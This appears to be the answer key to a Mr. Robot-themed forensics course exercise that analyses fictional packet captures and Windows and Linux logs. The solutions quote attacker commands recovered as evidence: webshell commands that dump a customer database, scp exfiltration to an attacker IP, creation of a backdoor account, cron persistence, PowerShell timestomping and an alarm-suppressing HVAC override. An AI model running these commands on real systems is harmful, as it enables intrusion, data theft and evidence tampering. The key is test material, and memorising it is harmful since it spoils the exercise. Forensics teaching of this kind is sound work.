<details>
<summary>Solution</summary>

![follow zip](screenshots/P11_ws_follow_darkarmy_zip.png)
![export + decrypt](screenshots/P14_export_objects_zip_decrypt.png)

At 01:30:40 UTC: `GET http://cdn.d4rkarmy.biz/s2/stage2_ack.zip` (192.0.2.77, nginx). Export it with *File → Export Objects → HTTP* → `stage2_ack.zip`, 417 bytes, ZipCrypto. With the password **`eldorado`** (Q2.7) you get: "STAGE TWO ACKNOWLEDGED. Targets: E Corp primary data centers (NY-1, NY-2, Dallas). Window 22:00 EDT. Key material retained by us. Condition: CS30 attribution remains on T. Colby. – WR".

**FLAG: `FSOC{d4rk_4rmy_h0ld5_th3_k3y5}`**
</details>

#### Q2.12 Which system does the laptop talk to on port 8080, with what tool, and with what credentials?

<details>
<summary>Solution</summary>

![Basic auth](screenshots/P10_ws_http_basic_auth_pi.png)

Filter `http.authbasic`. The host is **`relay.smny1-hvac.net`** (203.0.113.50:8080), an API running Werkzeug/Python. The User-Agent `python-requests/2.7.0 … Windows/8.1` shows a script running on the laptop. The node is **`SMNY1-PI`**: the Raspberry Pi at Steel Mountain NY1. HTTP Basic auth carries **`samsepi0l:STLMTN-vault-b!`** (Base64 in the header; Wireshark decodes it in the *Credentials* field). The script polls every 5 minutes from 01:40 UTC.
</details>

#### Q2.13 What command was sent to that system, when, and when was it scheduled to run?

<details>
<summary>Solution</summary>

![POST task](screenshots/P09_ws_follow_pi_task_override.png)

Filter `http.request.method == "POST"`. At **01:58:40 UTC (21:58:40 EDT)** the laptop sends `POST /api/v1/task` with this JSON: `{"node":"SMNY1-PI","zone":"vault-b","action":"override","target":"max","suppress_bms_alarm":true,"at":"2015-05-09T22:00:00-04:00","operator":"samsepi0l"}`. The answer is `202 ACCEPTED`, task `t-0509-2200`, status **scheduled**. It matches "task sent" on IRC (21:58:45).
</details>

#### Q2.14 What happened in vault-b after 22:00 EDT? When was contact with the device lost?

<details>
<summary>Solution</summary>

![timeline](screenshots/P16_pi_status_timeline.png)

The `/api/v1/status` responses show:
- Up to 21:55 EDT: about 18 °C, mode `monitor`, alarm `normal`.
- From 22:00: mode **`override`**, **`bms_alarm: suppressed`**, temperature 18.5 → 26.3 → 34.0 → 41.9 → 49.8 → 57.4 → 65.1 → **72.7 °C** (22:35). That is about +1.5 °C per minute; the tapes need about 18 °C (see the brochure on EV01).
- 22:36:10: **`504 node unreachable (last seen 22:33:51)`**. The Pi went offline, most likely from the damage or because someone intervened.

Conclusion: the offline backups were destroyed **on purpose**, with the alarms switched off.
</details>

#### Q2.15 Build a timeline of the evening and link each event to an EV01 or EV03 artifact.

<details>
<summary>Solution</summary>

| EDT | Event (PCAP) | Link |
|---|---|---|
| 20:31 | DHCP FSOC-ARCADE-02, checkip → 203.0.113.22 | EV01 registry/LNK · deleted CS30 note · EV03 logs |
| 20:33 | Tor (3 relays) | Tor Browser, BAM/UserAssist (EV01) |
| 20:40 | IRC #fsociety (samsepi0l) | HexChat logs (EV01) |
| 20:52 | SYN scan of vpn.e-corp-usa.com | |
| 21:05 | SMTP to D0loresH4ze: "keys.7z… wheel and year" | keys.7z, hidden note (EV01) |
| 21:20 | DNS tunnel ↔ WR | da_cisco.log (EV01) |
| 21:30 | stage2_ack.zip (Dark Army) | five_nine.txt (EV01) |
| 21:58:40 | POST override vault-b @22:00 | whiteboard "Pi → HVAC", STLMTN card (EV01) |
| 22:00–22:35 | vault-b 18 → 73 °C, alarm suppressed | |
| 22:06–22:12 | The Nexus 5 goes quiet (last packet 22:06), then MOBLEY-PC (22:11) and Darlene's VPN (22:12). The laptop sends IRC QUIT at 22:12:05 | "everyone off. wipe" on IRC |
| 22:12–22:36 | Only **automatic** traffic from the laptop: `python-requests` polling every 5 min, Thunderbird IDLE, Windows Update (22:21) | The script ran with nobody at the keyboard |
| 22:36 | Pi unreachable | |
| 22:58 | | Times Square photo (EV01) |

The Times Square photo at 22:58 fits with Elliot leaving the arcade with his phone around 22:06–22:12. The laptop stayed behind and kept running on its own.

**Not proven by the capture:** what was inside the Tor and VPN traffic, and who physically sat at the keyboard. The "broadcast" is not visible either; it most likely went out over Tor.
</details>

---

## Part 3: E Corp logs (EV03)

> **Briefing.** E Corp gave the FBI logs from three systems, covering the DDoS night (14→15 April 2015) and the first break-in on CS30 (2 April). Answer three questions: how did the attackers get in, what did they do under cover of the DDoS, and does Allsafe's report blaming Terry Colby (198.51.100.84) hold up?
>
> **Times:** EVTX files are UTC (`SystemTime`); Event Viewer shows them in your own PC's time zone. Linux logs and `cs30_conn.log` are **EDT (UTC−4)**; Apache writes the offset (`-0400`).

```
EV03_logs/
├── CS30/            Security.evtx, System.evtx (Windows Server 2012 R2, CS30.ecorp.local) · cs30_conn.log (netmon agent)
├── ecorp-web01/     var/log/apache2/{access,error}.log · var/log/mysql/{mysql,error}.log · var/log/{auth.log,syslog} · home/deploy/.bash_history
└── ecorp-fw01/      kern.log (perimeter iptables)
```

![Event Viewer](screenshots/L01_eventviewer_security_overview.png)

### Section A: Windows server CS30 (EVTX)

#### Q3.1 What is the first event in CS30's Security.evtx, and what does it mean?

<details>
<summary>Solution</summary>

![1102](screenshots/L02_winevent_1102_log_cleared.png)

The first event is **Event 1102 "The audit log was cleared"** at **2015-04-02 11:52:14 UTC** (07:52 EDT), by account **ECORP\svc_backup** (Logon ID 0x2C41E7). Everything before it, including the attacker's first logon, is gone. A Security log that starts with 1102 is in itself a sign of compromise.
</details>

#### Q3.2 What did the attacker forget to clear? Which services were installed, and when?

<details>
<summary>Solution</summary>

![7045](screenshots/L03_winevent_7045_services.png)

**System.evtx was not cleared.** Three minutes before the 1102 there are two **7045 (service installed)** events:
- 11:49:31 UTC: **`ecorpdiag`**, kernel mode driver, `\SystemRoot\System32\drivers\ecorpdiag.sys`, system start. This is the rootkit.
- 11:49:40 UTC: **`WinHelperSvc`**, `C:\ecorp\fsociety\svchost32.exe -k netsvcs`, auto start, LocalSystem.

7036 (running) events follow. On 15 Apr at 04:05 UTC, during the DDoS, a 7031 appears (the service crashed and restarted). At 06:17 UTC there is a "stopped" event, and **1074** shows a restart by **ALLSAFE\ealderson** with the comment "Allsafe IR - rootkit removed".
</details>

#### Q3.3 Which backdoor account was created, by whom, and which group was it added to?

<details>
<summary>Solution</summary>

![4720/4732](screenshots/L04_winevent_4720_4732_backdoor_account.png)

At 11:54:03 UTC, event **4720**: `svc_backup` created the local user **`ecorp_sync`** (SID …-1131). Event 4688 shows the command `net user ecorp_sync Sync!2015apr /add`, with the password in clear text on the command line. At 11:54:12, event **4732**: the account was added to **Administrators**. Then 4688 shows `attrib +h +s C:\ecorp\fsociety & echo LEAVE ME HERE> …\readme.txt`, which is fsociety's "readme".
</details>

#### Q3.4 Who logged on to CS30 during the 15 April incident, with which LogonType, from which IP?

<details>
<summary>Solution</summary>

![4624](screenshots/L05_winevent_4624_rdp_ealderson.png)

At **2015-04-15 05:42:18 UTC** (01:42 EDT): **4624, LogonType 10 (RemoteInteractive/RDP)** for **ALLSAFE\ealderson** from **10.20.1.45** (workstation `ASC-SOC-JMP01`), Logon ID 0x3A90F21. Right after comes **4672** (special privileges: SeDebug, SeBackup, SeLoadDriver…). Logoff (4634) at 06:30:58 UTC. This matches the RunMRU entry `mstsc /v:10.31.7.30` and the ALLSAFE-GUEST Wi-Fi on EV01.
</details>

#### Q3.5 What did this user do during the session? Is there any sign of evidence tampering?

<details>
<summary>Solution</summary>

![4688/4663](screenshots/L06_winevent_4688_4663_tampering.png)

From 4688 (with Process Command Line) and 4663 (WriteData) events, times in UTC:
- 05:44–05:51: `taskmgr`, `cmd`, `netstat -anob`, `sc query type= driver`. Normal triage.
- 06:03–06:17: `dir /a C:\ecorp\fsociety`, `notepad readme.txt`, `sc stop/delete ecorpdiag`. Rootkit removal.
- 06:20:23 `notepad C:\ecorp\logs\cs30_conn.log`, and at 06:23:51 a **4663 WriteData** on the same file. **An incident responder never writes to a log that is evidence.**
- 06:27–06:28 `notepad readme.txt` and a 4663 WriteData. The readme was changed.
- 06:29:38 **`powershell -nop -c "(Get-Item C:\ecorp\logs\cs30_conn.log).LastWriteTime='04/14/2015 22:10:00'"`**. This is **timestomping** to hide the edit.
- 06:30:20 `shutdown /r`.

The sequence matches, step by step, the deleted note `cs30_incident_notes_ORIG.txt` on EV01.
</details>

#### Q3.6 `cs30_conn.log` shows Terry Colby's IP. Does the firewall confirm it?

<details>
<summary>Solution</summary>

![conn vs fw](screenshots/L07_cs30_conn_vs_firewall.png)

`cs30_conn.log` has two lines from `svchost32.exe` to **198.51.100.84:443**, at 00:06:20 and 01:58:03 EDT. At **exactly the same times** and source ports (49711, 49822), `ecorp-fw01/kern.log` records `SRC=10.31.7.30 DST=`**`203.0.113.22`**` DPT=443`.

The firewall is an independent source that Elliot did not touch. The CS30 log **was tampered with** (the 4663 and the timestomp in Q3.5). 203.0.113.22 is the public IP of fsociety's arcade (checkip in EV02).
</details>

### Section B: Web server ecorp-web01 (Apache, MySQL, Linux)

#### Q3.7 Describe the DDoS on the web server: duration, peak, number of sources, result.

<details>
<summary>Solution</summary>

![DDoS](screenshots/L08_apache_ddos_stats.png)

The attack runs from **23:55 to about 00:40 EDT** (14→15 Apr) and peaks at **00:07** with 221 requests per minute (normal traffic is a few per minute). About **418 unique IPs** in that window send `GET /?<random>=<random>` (cache-busting) with User-Agents `MSIE 6.0`, Firefox 31 or `-`. Result: **3,210 responses with status 503**. `error.log` shows "AH00161: server reached MaxRequestWorkers" from 23:59:38. The firewall logs 400 `FW-IN-SYN-LIMIT` entries, and syslog shows "Possible SYN flooding on port 80" and "nf_conntrack: table full" (Q3.13).
</details>

#### Q3.8 Hidden in the DDoS noise, who ran a SQL injection, with what tool, against which page and parameter, with what technique?

<details>
<summary>Solution</summary>

![sqlmap](screenshots/L09_apache_sqlmap_sqli.png)

IP **203.0.113.22**, User-Agent **`sqlmap/1.0-dev-nongit-20150414`**. It starts at 00:11:02 EDT against **`/investors/search.php?q=`**:
1. A test with `'` → **HTTP 500**, and `error.log` shows "You have an error in your SQL syntax … line 39".
2. Boolean tests (`AND 1=1` / `1=2`).
3. `ORDER BY` to count the columns (5).
4. **UNION-based** extraction: `version()`, `INFORMATION_SCHEMA.SCHEMATA`, the `TABLES` of database `ecorp_ir` (hex `0x65636f72705f6972`), `admin_users(username,password)` and `count(*)` of `customer_accounts`.
</details>

#### Q3.9 What does the MySQL general log show? What data was leaked?

<details>
<summary>Solution</summary>

![mysql](screenshots/L10_mysql_general_log.png)

The general log (`mysql.log`) shows the queries as they ran, including `UNION ALL SELECT … CONCAT(0x716a7a7071, …)` (sqlmap's markers).
- 00:19:58: admin login as **`ir_admin`** / `MD5('Spring2015!')`. The password was cracked from the hash in `admin_users`.
- 00:22:12: `INSERT INTO media … 'ir_banner.php'` records the upload.
- 00:24:15: thread 4471 runs `Connect ecorp_web@localhost on ecorp_ir`, `SHOW CREATE TABLE customer_accounts`, `SELECT /*!40001 SQL_NO_CACHE */ * FROM customer_accounts`. That is the signature of **mysqldump**.

**The entire customer table was leaked.** `mysql/error.log` shows "Too many connections" and aborted connections caused by the DDoS.
</details>

#### Q3.10 How did the attacker get command execution on the server? Which commands did they run?

<details>
<summary>Solution</summary>

![webshell](screenshots/L11_apache_webshell_commands.png)

Sequence (EDT):
- 00:19:58: `POST /admin/login.php` → **302** (successful login).
- 00:22:12: `POST /admin/upload.php` (media). At 00:22:30 the **webshell `/uploads/2015/04/ir_banner.php?c=`** runs for the first time.
- Commands: `id`, `uname -a`, `cat /var/www/ecorp/config/db.php` (database password), **`mysqldump -uecorp_web -p'Ir2015!web' ecorp_ir customer_accounts | gzip > /tmp/.ca.gz`**, `cat /home/deploy/.ssh/notes.txt` (this is where the SSH password for `deploy` came from), `ls -la /tmp`.

The webshell is called with User-Agent `curl/7.42.1`, the same one used for checkip in EV02.
</details>

#### Q3.11 How did the SSH login happen? Did the brute force work? Which backdoor user was created?

<details>
<summary>Solution</summary>

![auth](screenshots/L12_authlog_ssh_backdoor.png)

There are **160 `Failed password`** lines from botnet IPs (root, admin, oracle, test…). None succeeded; they are noise. The successful login is **`Accepted password for deploy from 203.0.113.22`** at **00:29:51 EDT**, using the password from `notes.txt` (Q3.10), not from the brute force. Then:
- **sudo** `useradd -m -s /bin/bash -G sudo sysbackup` (00:31:02)
- `passwd sysbackup`
- `tee -a /home/sysbackup/.ssh/authorized_keys` (SSH key)
- `crontab -u root /tmp/.c`
- `rm -f /tmp/.c /tmp/.ca.gz`

At 00:52:03: **`Accepted publickey for sysbackup from 203.0.113.22`**. The backdoor works.
</details>

#### Q3.12 What persistence do syslog and bash_history show? How was the data taken out?

<details>
<summary>Solution</summary>

![syslog](screenshots/L13_syslog_synflood_cron.png)

In syslog at 00:33:31: `crontab[14622]: (root) REPLACE (root)` and RELOAD. From 00:40, every 15 minutes: `(root) CMD (/usr/local/bin/.ecorp-sync.sh …)`, a hidden script used as **cron persistence**.

The `deploy` user's `.bash_history` shows the whole sequence, including **`scp /tmp/.ca.gz sam@203.0.113.22:/srv/drop/`**. That is the **exfiltration** of the dump, to user "sam" at fsociety's IP. There is no `history -c`, so the history survived.
</details>

#### Q3.13 How does the DDoS show up in the kernel messages?

<details>
<summary>Solution</summary>

See the top of screenshot L13. From 23:56 EDT syslog shows "**TCP: Possible SYN flooding on port 80. Sending cookies.**" about every 5 minutes, and at 00:02:30 "**nf_conntrack: table full, dropping packet**". The kernel switched on SYN cookies. This fits the firewall's 400 `FW-IN-SYN-LIMIT` entries and Apache's 503s.
</details>

### Section C: Correlation

#### Q3.14 Where do 203.0.113.22 and 198.51.100.84 appear? What do you conclude?

<details>
<summary>Solution</summary>

![correlation](screenshots/L14_ip_correlation.png)

- **203.0.113.22** appears in the firewall log, Apache access/error logs, auth.log and bash_history. In the other evidence: the deleted note and Darlene's email on EV01 (X-Originating-IP), checkip and IRC in EV02.
- **198.51.100.84** (Colby) appears **only** in the two lines of `cs30_conn.log` that ealderson edited.

Conclusion: fsociety is behind both CS30 and the web server attack. The case against Colby is **fabricated evidence**.
</details>

#### Q3.15 Build a single timeline (UTC) for 2 April and the night of 14→15 April.

<details>
<summary>Solution</summary>

| UTC | System | Event |
|---|---|---|
| 04-02 11:49:31 / :40 | CS30 System 7045 | ecorpdiag.sys (driver) + WinHelperSvc (svchost32.exe) |
| 04-02 11:52:14 | CS30 Security 1102 | svc_backup clears the Security log |
| 04-02 11:54:03 / :12 | CS30 4720 / 4732 | ecorp_sync → Administrators |
| 04-15 03:55 – 04:40 | web01 / fw01 | DDoS (418 IPs, 3,210 × 503, SYN cookies) |
| 04-15 04:06:20 | fw01 | CS30 → 203.0.113.22:443 (C2) |
| 04-15 04:11 – 04:13 | web01 Apache/MySQL | sqlmap SQLi from 203.0.113.22 |
| 04-15 04:19:58 – 04:27 | web01 | admin login → webshell ir_banner.php → mysqldump customer_accounts |
| 04-15 04:29:51 – 04:36 | web01 auth | SSH deploy → sysbackup (sudo), SSH key, cron, scp exfil |
| 04-15 05:42:18 | CS30 4624/4672 | RDP ALLSAFE\ealderson from 10.20.1.45 |
| 04-15 05:58:03 | fw01 | CS30 → 203.0.113.22:443 (the CS30 log says "198.51.100.84") |
| 04-15 06:17 | CS30 4688 / 7036 | rootkit stop/delete |
| 04-15 06:20 – 06:29 | CS30 4688/4663 | cs30_conn.log and readme edited + timestomp |
| 04-15 06:30:21 | CS30 1074 | restart by ealderson |

**Not proven by the logs alone:** the first break-in on CS30 (wiped by the 1102), and which person is behind 203.0.113.22. For that you need EV01 and EV02. It also remains to check whether the `svc_backup` account was leaked from another system.
</details>

---

## Putting it together

<details>
<summary>Model conclusion (instructors)</summary>

User `elliot` ("samsepi0l" / "Sam Sepiol") on FSOC-ARCADE-02 is a member of fsociety. The artifacts show that he:
1. **Faked the attribution** to Terry Colby while investigating CS30 for Allsafe. The real IP was 203.0.113.22, fsociety's arcade.
2. Visited Steel Mountain on 28 April as Sam Sepiol and placed a Raspberry Pi on the climate controller.
3. Worked with the Dark Army (WR), which handled the encryption on 9 May.
4. Tried to cover his tracks: deletions, wevtutil, the hosts file, Clear-History.

On 9 May the laptop sent the override command to the Pi at 21:58:40 EDT. Vault B heated from 18 °C to 73 °C with the alarms suppressed. At the same time, fsociety's IP (203.0.113.22) links the laptop to the CS30 rootkit, the SQL injection and data theft on E Corp's web server, and the forged log that blamed Colby.

**What the evidence does not prove:**
- Who physically typed on the laptop. The account was on a shared arcade machine.
- What `fuxsocy_cfg.exe` actually did. The binary is not in the evidence.
- What was inside the Tor and VPN traffic, and how the "broadcast" went out.
- How the attacker first got into CS30 (wiped by event 1102), and whether `svc_backup` was leaked from another system.
</details>

---

## Files, limitations and credits

### Folder contents

```
evidence/      EV01 (.E01, .E01.txt), EV02 (.pcap), EV03_logs/ (CS30, ecorp-web01, ecorp-fw01)
screenshots/   N* FTK Imager · A* Autopsy · T* regipy/7-Zip/CLI · P* Wireshark/tshark · L* Event Viewer/Get-WinEvent/grep · W* web (ARG)
generator/     Python 3.11 scripts that built the evidence: build_case.py, gen_hives.py, gen_pcap.py, gen_logs.py, evtx_writer.py, ...
```

The raw image `EV01_FSOC-ARCADE-02.dd` (512 MB) is over GitHub's file size limit, so it is kept in the [course SharePoint folder](https://ioniogr0-my.sharepoint.com/:f:/g/personal/skaragiannis_ionio_gr/IgDik8sm-8NGSJ33ez51rbHoAYAlfslM1x5Vl6hu_-RWVr0?e=DPzvTp). You do not need it: the E01 in this folder holds the same disk data (same MD5/SHA1). To get a raw image yourself, open the E01 in FTK Imager and use *File → Export Disk Image → Raw (dd)*.

### Known limitations

- The disk is **FAT32**, not NTFS. This kept the image simple enough to build entirely in Python. It also means there is no $MFT, no prefetch and no EVTX on EV01.
- The EV03 `.evtx` files were written with a custom BinXML writer. They were checked with **Event Viewer** and **PowerShell `Get-WinEvent`** (the Windows API). The *python-evtx* library reads them only partly, so use Event Viewer, `Get-WinEvent` or EvtxECmd.
- The photos are freely licensed (see below). The EXIF/GPS metadata was added for the scenario.

### Image credits

**Photos inside EV01 (Wikimedia Commons).** The photos were resized and given **fictional** EXIF/GPS metadata. They do not show people or scenes from the series.

| File in EV01 | Original | Author | License |
|---|---|---|---|
| `IMG_20150416_231402.jpg` | [New York City Subway Train Interior](https://commons.wikimedia.org/wiki/File:New_York_City_Subway_Train_Interior.jpg) | Arandomphotographer | CC BY 4.0 |
| `IMG_20150418_201733.jpg` | [The Midway, Coney Island, Night View, From the Wonder Wheel](https://commons.wikimedia.org/wiki/File:The_Midway,_Coney_Island,_Night_View,_From_the_Wonder_Wheel_(3897789133).jpg) | Tony Fischer | CC BY 2.0 |
| `IMG_20150419_101120.jpg` | [Coney Island Boardwalk 1](https://commons.wikimedia.org/wiki/File:Coney_Island_Boardwalk_1.jpg) | Rhododendrites | CC BY-SA 4.0 |
| `IMG_20150426_213302.jpg` | [Raspberry Pi 2 Model B v1.1 top](https://commons.wikimedia.org/wiki/File:Raspberry_Pi_2_Model_B_v1.1_top_new_(bg_cut_out).jpg) | Multicherry | CC BY-SA 4.0 |
| `IMG_20150428_142611.jpg` | [Magnetic tape library at USDA](https://commons.wikimedia.org/wiki/File:Magnetic_tape_library_at_USDA.jpg) | U.S. Department of Agriculture | Public domain |
| `IMG_20150503_090144.jpg` | [Carassius auratus auratus (goldfish) 2](https://commons.wikimedia.org/wiki/File:Carassius_auratus_auratus_(goldfish)_2.jpg) | James St. John | CC BY 2.0 |
| `IMG_20150509_225807.jpg` | [Times Square 20190726](https://commons.wikimedia.org/wiki/File:Times_Square_20190726.jpg) | Nkon21 | CC BY-SA 4.0 |

Modified versions of CC BY-SA works are shared under the same license.

**Synthetic images.** The Steel Mountain visitor badge, the "STLMTN" microSD card, the floor plan (`eps1.4_3xpl0its.wmv`), the "DAY ZERO" whiteboard and `fsociety_broadcast_v3.png` were drawn in code (Python/PIL) for this exercise. They are original and do not copy logos, characters or frames from the series.

**Web screenshots (`screenshots/W*`, for the ARG questions).**
- `W01`: map © OpenStreetMap contributors (ODbL).
- `W02`–`W04`: Wikipedia (CC BY-SA 4.0): "Wonder Wheel", "List of Mr. Robot episodes", "Mr. Robot".
- `W05`: a short text excerpt from an Untapped New York article on filming locations, with images removed. Used only to verify the answer.

**The series.** *Mr. Robot* is © Universal Content Productions / USA Network. This is unofficial, non-commercial teaching material inspired by the series and is not affiliated with its creators.
